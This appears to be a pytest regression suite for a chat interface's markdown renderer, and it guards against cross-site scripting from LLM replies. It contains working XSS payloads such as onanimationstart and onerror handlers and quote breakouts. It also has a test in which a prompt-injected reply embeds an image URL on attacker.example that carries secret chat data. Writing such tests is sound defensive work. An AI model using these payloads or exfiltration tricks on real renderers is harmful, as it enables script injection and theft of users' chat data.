"""Regression tests for the HUD markdown renderer (client/markdown.js).

The renderer used String.replace with a plain replacement string to restore code
placeholders, so `$&`, `$'` and `` $` `` inside code were expanded. Combined with a link
URL that swallowed a placeholder, `` $` `` injected earlier HTML (with a `"`) into an
href and turned the rest of the code block into attributes such as onanimationstart:
a zero-click XSS from any LLM reply. These tests run the real file under Node.
"""
import json
import shutil
import subprocess
from pathlib import Path

import pytest

MARKDOWN_JS = Path(__file__).resolve().parent.parent / "client" / "markdown.js"

pytestmark = pytest.mark.skipif(shutil.which("node") is None, reason="node is not installed")

_HARNESS = """
global.window = { location: { origin: "http://localhost:8888" } };
global.document = { addEventListener() {} };
require(process.argv[1]);
const inputs = JSON.parse(require('fs').readFileSync(0, 'utf8'));
process.stdout.write(JSON.stringify(inputs.map(t => window.FrejaMarkdown.parseMarkdown(t))));
"""


def render(*texts):
    proc = subprocess.run(
        ["node", "-e", _HARNESS, str(MARKDOWN_JS)],
        input=json.dumps(list(texts)),
        capture_output=True,
        text=True,
        timeout=30,
        check=True,
    )
    return json.loads(proc.stdout)


def test_dollar_backtick_in_code_inside_link_does_not_inject_attributes():
    payload = (
        "[y](/x/```$` style=animation-name:ambientBreathe;animation-duration:1s "
        "onanimationstart=alert(1) x=```)"
    )
    (html,) = render(payload)
    # The code block may render, but never as attributes of an <a> tag.
    assert "<a " not in html
    assert 'onanimationstart=alert(1) x=</code>' in html


def test_replacement_patterns_in_code_render_literally():
    (html,) = render("`s/x/$&/` and `$'` and ```a $` b```")
    assert "<code>s/x/$&amp;/</code>" in html
    assert "<code>$&#039;</code>" in html
    assert "<code>a $` b</code>" in html


def test_forged_placeholders_are_neutralised():
    (html,) = render("`real` \u0000INLINE_CODE_0\u0000 __INLINE_CODE_0__")
    assert html.count("<code>real</code>") == 1


def test_protocol_relative_links_are_not_rendered_as_relative_links():
    html_a, html_b, html_ok = render(
        "[bad](//evil.example/login)", "[bad](/\\evil.example)", "[doc](/api/docs/r.md)"
    )
    assert "<a " not in html_a
    assert "<a " not in html_b
    assert 'data-doc-url="/api/docs/r.md"' in html_ok


def test_image_url_cannot_break_out_into_script():
    """An image URL with a quote must never end up inside an inline JS handler."""
    (html, ok) = render("![x](/media/');alert(1)//)", "![x](/media/selfies/a.jpg)")
    assert "onclick" not in html
    # Only plain generated media file names are shown inline (2026-12-17 audit).
    assert "<img " not in html
    assert "<img " in ok and "onclick" not in ok


# --- 2026-12-16 audit: link pass rescanned the generated <img alt="..."> ---------------------

from html.parser import HTMLParser  # noqa: E402


def _event_handler_attrs(html):
    """Every (tag, attr) pair whose attribute name is an inline event handler (on*)."""
    found = []

    class _P(HTMLParser):
        def handle_starttag(self, tag, attrs):
            found.extend((tag, name) for name, _ in attrs if name.lower().startswith("on"))

        handle_startendtag = handle_starttag

    _P().feed(html)
    return found


def test_link_inside_image_alt_cannot_inject_img_attributes():
    payload = (
        "![[a](http://127.0.0.1:1/x) "
        "[x](https://e.com/x/onerror=location='javascript:alert%281%29'//)"
    )
    (html,) = render(payload)
    assert _event_handler_attrs(html) == []
    # Only the copy button of code blocks may carry onclick; there is none here.
    assert "onerror" not in html.split("<img", 1)[-1].split(">", 1)[0]


def test_web_page_title_in_source_link_cannot_inject_attributes():
    """gemini.js appends `**Källa:** [<page title>](<url>)`; the title is attacker-controlled."""
    title = "Home] ![[a](http://127.0.0.1:1/x) [x](https://e.com/x/onerror=alert(1)//)"
    (html,) = render(f"Svar.\n\n**Källa:** [{title}](https://example.com/page)")
    assert _event_handler_attrs(html) == []


def test_images_and_links_still_render():
    (html,) = render("![selfie](/media/selfies/a.jpg) and [site](https://example.com)")
    assert '<img src="/media/selfies/a.jpg" alt="selfie"' in html
    assert '<a href="https://example.com" target="_blank"' in html
    assert "\u0000" not in html


def test_inline_code_in_alt_is_dropped_not_restored_into_attribute():
    (html,) = render("![`x\"y`](/media/selfies/i.png)")
    img = html.split("<img", 1)[1].split(">", 1)[0]
    assert "<code>" not in img
    assert "\u0000" not in html


# --- #142: remote images are never fetched automatically -------------------------------------

def test_remote_image_becomes_a_link_not_an_img():
    """A prompt-injected reply must not make the browser fetch an attacker URL on render."""
    (html,) = render("![x](https://attacker.example/p?d=secret-chat-data)")
    assert "<img" not in html
    assert '<a href="https://attacker.example/p?d=secret-chat-data"' in html
    assert _event_handler_attrs(html) == []


def test_remote_image_with_link_syntax_in_alt_stays_inert():
    (html,) = render("![[a](https://e.com/x) b](https://attacker.example/i.png)")
    assert "<img" not in html
    assert _event_handler_attrs(html) == []
